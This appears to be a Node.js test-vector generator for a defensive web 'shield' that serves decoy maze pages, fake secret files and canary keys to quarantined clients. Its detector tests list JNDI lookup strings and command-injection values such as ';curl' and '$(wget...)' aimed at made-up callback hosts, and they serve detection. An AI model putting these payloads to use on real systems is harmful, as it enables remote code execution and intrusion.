// Writes tests/maze_vectors.json: the inputs below and what the Node.js engine makes of them. The Python and Go
// tests must produce the same bytes from the same inputs. Every name, word and address in here is made up.
//   node tools/gen_maze_vectors.mjs
import fs from 'node:fs';
import { Shield, callbackHost } from '../node/redme-shield.mjs';

process.env.REDME_SHIELD_QUIET = '1';
const central = (host, i) => `https://${host}/c/tr1_0123456789_01234567_89abcdef_zc_${i.toString(16).padStart(16, '0')}`;
const V = {
  note: 'Shared vectors for the follow-up pages, read by the Node.js, Python and Go tests; written by tools/gen_maze_vectors.mjs. Every name, word, host and address here is made up. `pages`: with the seed, rule-server address, policy section and time given here, the link `token` requested by `ip` (quarantined) gives exactly `body` in every engine; `stack` is the runtime mark the engine picks page descriptions by, `stream` whether the response can be written piece by piece.',
  seed: 'maze-vector-seed-0123456789abcdef',
  url: 'https://rules.example',
  ip: '45.7.7.7',
  other_ip: '45.8.8.8',
  wall: 1900000000,
  section: {
    mode: 'on', salt: 'zzsalt0001', limits: { conc: 2, drip_ms: 4000, drip_bps: 64 },
    notice: 'NOTICE: a made-up "test" <notice> & nothing more.',
    words: ['aa', 'bb', 'cc', 'dd', 'ee', 'ff', 'gg', 'hh', 'ii', 'jj'],
    central: [central('rules.example', 1), central('other.example', 2), central('rules.example', 3)],
    tpl: [
      { id: 'a1', layer: 1, ct: 'json', shape: 'doc', title: 'Made-up index', fields: [['one', 'word2'], ['two', 'hex', 8], ['when', 'ts'], ['size', 'int', 500], ['list', 'link', 2], ['conf', 'link', 3], ['file', 'link', 4]] },
      { id: 'a2', layer: 1, ct: 'html', shape: 'doc', title: 'Made-up page', fields: [['List', 'link', 2], ['Conf', 'link', 3], ['Build', 'hex']] },
      { id: 'a3', layer: 1, ct: 'yaml', shape: 'doc', title: 'made-up layout', fields: [['name', 'word2'], ['next', 'link']] },
      { id: 'a4', layer: 1, ct: 'xml', shape: 'doc', title: 'made-up map', fields: [['list', 'link', 2], ['n', 'int']] },
      { id: 'a5', layer: 1, ct: 'json', shape: 'doc', st: 'python', title: 'Made-up python index', fields: [['title', 'word2'], ['notice', 'id'], ['conf', 'link', 3]] },
      { id: 'b1', layer: 2, ct: 'json', shape: 'list', wrap: 'rows', next: 'more', fields: [['id', 'id'], ['name', 'word2'], ['n', 'int', 50], ['ref', 'link']], n: [2, 4] },
      { id: 'b2', layer: 2, ct: 'yaml', shape: 'list', fields: [['id', 'id'], ['name', 'word2'], ['when', 'ts']], n: [2, 3] },
      { id: 'b3', layer: 2, ct: 'xml', shape: 'list', fields: [['id', 'id'], ['ref', 'link', 3]], n: [1, 3] },
      { id: 'b4', layer: 2, ct: 'html', shape: 'list', wrap: 'Made_up_rows', next: 'Older', fields: [['Id', 'id'], ['Ref', 'link', 3], ['File', 'link', 4]], n: [2, 3] },
      { id: 'b5', layer: 2, ct: 'json', shape: 'list', st: 'go', fields: [['k', 'hex', 4]], n: [64, 64] },
      { id: 'c1', layer: 3, ct: 'dotenv', shape: 'kv', keys: [['ZZ_KEY', 'canary_key'], ['ZZ_URL', 'canary_uri'], ['ZZ_HOOK', 'central'], ['ZZ_BUILD', 'hex', 12]] },
      { id: 'c2', layer: 3, ct: 'ini', shape: 'kv', title: 'zz', keys: [['key', 'canary_key'], ['n', 'int'], ['hook', 'central']] },
      { id: 'c3', layer: 3, ct: 'yaml', shape: 'kv', title: 'zz settings', keys: [['key', 'canary_key'], ['dsn', 'canary_uri']] },
      { id: 'c4', layer: 3, ct: 'xml', shape: 'kv', title: 'zz', keys: [['key', 'canary_key'], ['back', 'link', 2]] },
      { id: 'c5', layer: 3, ct: 'json', shape: 'kv', keys: [['key', 'canary_key'], ['hook', 'central'], ['issued', 'ts']] },
      { id: 'c6', layer: 3, ct: 'ini', shape: 'kv', st: 'node', keys: [['key', 'canary_key']] },
      { id: 'd1', layer: 4, ct: 'bin', shape: 'drip', label: 'Made-Up.bin' },
      { id: 'd2', layer: 4, ct: 'bin', shape: 'drip', st: 'go', label: 'made-up-2.bin' },
    ],
  },
  chain: { oast: ['.zz-oast.example', '.cbk.zz-test.example'] },
};

const quiet = { seed: V.seed, url: V.url, logger: () => {} };
const pages = [];
let prefix = '';
let orig = '';
for (const stack of ['node', 'python', 'go']) {
  for (const stream of [false, true]) {
    const s = new Shield(quiet);
    s._mzWall = () => V.wall;
    let clock = 0;
    s._mzClock = () => (clock += 61_000); // every request in a minute of its own: the per-minute limits are not what is measured here
    const r = s._mazeTry(V.section, { stack });
    prefix = r.prefix;
    orig = s._orig(V.ip);
    s._quarantineIp(V.ip);
    const t = V.wall - 7200; // signed two hours ago: longer than a quarantine lasts, so only the local quarantine counts
    for (let layer = 1; layer <= 4; layer++) {
      for (let cur = 0; cur < 8; cur++) {
        const token = s._mazeToken(t, orig, 'ab12cd34', layer, cur);
        const d = s.decideRequest({ path: `${prefix}${token}`, clientIp: V.ip, _stream: stream });
        if (!d || d.status !== 200) throw new Error(`no page for ${stack} ${stream} ${layer} ${cur}`);
        const row = { stack, stream, layer, cur, token, ct: d.contentType };
        if (d.drip) Object.assign(row, { drip: { total: d.drip.total, bps: d.drip.bps, ms: d.drip.ms, head_hex: s._mazeDripHead(d.drip, 70).toString('hex') }, disposition: d.headers['Content-Disposition'] });
        else row.body = d.body;
        // one row per distinct page: the cursor wraps around the candidates
        if (!pages.some((p) => p.stack === stack && p.stream === stream && p.layer === layer && (p.body !== undefined ? p.body === row.body : row.drip && p.drip && p.disposition === row.disposition))) pages.push(row);
      }
    }
    s.close();
  }
}

// The decoy line, and a walk from it.
const s = new Shield(quiet);
s._mzWall = () => V.wall;
s._mazeTry(V.section, { stack: 'node' });
const decoys = {};
for (const path of ['/.env', '/.aws/credentials', '/.gitlab-ci.yml', '/.kube/config', '/.npmrc', '/wp-config.php', '/backup.sql', '/.ssh/id_rsa', '/.git/config', '/.git/head', '/.docker/config.json']) {
  const fresh = new Shield(quiet);
  fresh._mzWall = () => V.wall;
  fresh._mazeTry(V.section, { stack: 'node' });
  decoys[path] = fresh.decideRequest({ path, clientIp: V.ip }).body;
  fresh.close();
}
// Canaries: the first form (always recognised), and the second form used while the `chain` section is in force.
const plain = new Shield(quiet);
const tied = new Shield(quiet);
tied._mazeTry(V.section, { stack: 'node', chain: V.chain });
const canary = {
  first: { decoy: plain.mintCanary(V.ip, '/.env'), dlp: plain.mintCanary(V.ip, 'dlp') },
  second: { decoy: tied.mintCanary(V.ip, '/.env'), dlp: tied.mintCanary(V.ip, 'dlp'), maze: tied._canaryFor(V.ip, '2', 'abc') },
};
const callback = [
  ['/a', 'x=${jndi:ldap://cb.zz-made-up.example:1389/a}', { h: 'cb.zz-made-up.example', k: 'jndi' }],
  ['/a', 'x=%24%7Bjndi%3Armi%3A%2F%2Fcb.zz-made-up.example%2Fa%7D', { h: 'cb.zz-made-up.example', k: 'jndi' }],
  ['/${jndi:dns://45.9.9.9/a}', '', { h: '45.9.9.9', k: 'jndi' }],
  ['/a', 'x=${jndi:ldap://10.1.2.3/a}', null],
  ['/a', 'x=${jndi:ldap://localhost/a}', null],
  ['/a', 'x=${jndi:x://cb.zz-made-up.example/a}', null],
  ['/a', 'x=jndi:ldap://cb.zz-made-up.example/a', null],
  ['/a', 'q=abc123.zz-oast.example', { h: 'abc123.zz-oast.example', k: 'oast' }],
  ['/a/x.y.cbk.zz-test.example/b', '', { h: 'x.y.cbk.zz-test.example', k: 'oast' }],
  ['/a', 'q=http://u1.zz-oast.example:8080/p', { h: 'u1.zz-oast.example', k: 'oast' }],
  ['/a', 'q=abc.zz-oast.example.org', null],
  ['/a', 'q=zz-oast.example', null],
  ['/a', 'q=.zz-oast.example', null],
  ['/a', 'q=abc.zz-oast.examples', null],
  ['/a', 'c=;curl http://cb.zz-made-up.example/x', { h: 'cb.zz-made-up.example', k: 'cmdi' }],
  ['/a', 'c=%3Bwget%20cb.zz-made-up.example%2Fx', { h: 'cb.zz-made-up.example', k: 'cmdi' }],
  ['/a', 'c=a|curl+https://cb.zz-made-up.example', { h: 'cb.zz-made-up.example', k: 'cmdi' }],
  ['/a', 'c=$(wget${IFS}cb.zz-made-up.example)', { h: 'cb.zz-made-up.example', k: 'cmdi' }],
  ['/a', 'c=a%26%26curl%2045.9.9.9', { h: '45.9.9.9', k: 'cmdi' }],
  ['/a', 'c=`curl cb.zz-made-up.example`', { h: 'cb.zz-made-up.example', k: 'cmdi' }],
  ['/a', 'c=%0acurl cb.zz-made-up.example', { h: 'cb.zz-made-up.example', k: 'cmdi' }],
  ['/a', 'q=curl cb.zz-made-up.example', null],
  ['/a', 'q=how+to+use+curl+with+example.com', null],
  ['/a', 'a=1&curl=example.com', null],
  ['/docs/curl/example.com', '', null],
  ['/a', 'c=;curl', null],
  ['/a', 'c=;curlexample.com', null],
  ['/a', 'url=https://partner.example/cb', null],
  ['/a', 'redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback&state=x', null],
  ['/a', 'next=//other.example/path', null],
  ['/a', 'webhook=http://hooks.example.net/in?x=1;y=2', null],
  ['/a', 'email=someone@example.com', null],
];
for (const [p, q, want] of callback) {
  const got = callbackHost(p, q, V.chain.oast);
  if (JSON.stringify(got) !== JSON.stringify(want)) throw new Error(`callback ${p}?${q}: ${JSON.stringify(got)}`);
}
V.expect = { prefix, orig, other_orig: s._orig(V.other_ip), pages, decoys, canary, callback };
fs.writeFileSync(new URL('../tests/maze_vectors.json', import.meta.url), `${JSON.stringify(V, null, 1)}\n`);
console.log(`${pages.length} pages, prefix ${prefix}`);
s.close(); plain.close(); tied.close();
